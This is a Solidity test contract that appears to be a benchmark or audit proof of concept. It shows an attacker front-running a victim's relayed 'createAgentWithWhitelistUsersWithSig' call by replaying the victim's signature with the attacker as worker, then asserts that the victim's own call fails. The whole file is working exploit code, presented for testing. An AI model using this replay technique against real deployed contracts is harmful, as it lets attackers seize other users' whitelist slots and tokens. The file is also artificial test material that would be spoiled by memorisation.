// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L03_r1 is ExhibitHarness {
    uint256 constant BOB_PK = 0xB0B;
    uint256 constant CAROL_PK = 0xCA201;
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER_URL = "https://server";

    function _sign(uint256 pk, bytes32 projectId, string memory proposal, string memory url)
        internal
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _calldata(
        bytes32 projectId,
        string memory proposal,
        address worker,
        string memory url,
        uint256 tokenId,
        bytes memory sig
    ) internal pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)",
            projectId,
            proposal,
            worker,
            url,
            tokenId,
            sig
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);
        _impact("front_run", 1);

        address bob = vm.addr(BOB_PK);
        address carol = vm.addr(CAROL_PK);
        address attacker = address(0xA77AC);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(bob);
        blueprint.addWhitelistAddress(carol);
        nft.mint(bob, 123);
        nft.mint(carol, 456);

        _victim(bob);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 carolProject = keccak256("carol-project");
        bytes32 bobProject = keccak256("bob-project");

        bytes memory carolSig = _sign(CAROL_PK, carolProject, PROPOSAL, SERVER_URL);
        bytes memory bobSig = _sign(BOB_PK, bobProject, PROPOSAL, SERVER_URL);

        // Before: Carol's legitimate whitelist agent creation succeeds.
        bytes memory carolData = _calldata(carolProject, PROPOSAL, address(0), SERVER_URL, 456, carolSig);
        vm.prank(carol);
        bool okBefore = _probe("whitelistAgentCreation", address(blueprint), carolData);
        assertTrue(okBefore, "before probe failed");

        // Attacker front-runs Bob's relayer using Bob's signature, consuming tokenId 123 and whitelist.
        bytes memory attackData = _calldata(bobProject, PROPOSAL, attacker, SERVER_URL, 123, bobSig);
        vm.prank(attacker);
        (bool attackOk,) = address(blueprint).call(attackData);
        assertTrue(attackOk, "front-run attack failed");

        // After: Bob's intended relayer call with the same signature now reverts.
        bytes memory bobData = _calldata(bobProject, PROPOSAL, address(0), SERVER_URL, 123, bobSig);
        vm.prank(bob);
        bool okAfter = _probe("whitelistAgentCreation", address(blueprint), bobData);
        assertFalse(okAfter, "after probe should revert");
    }
}
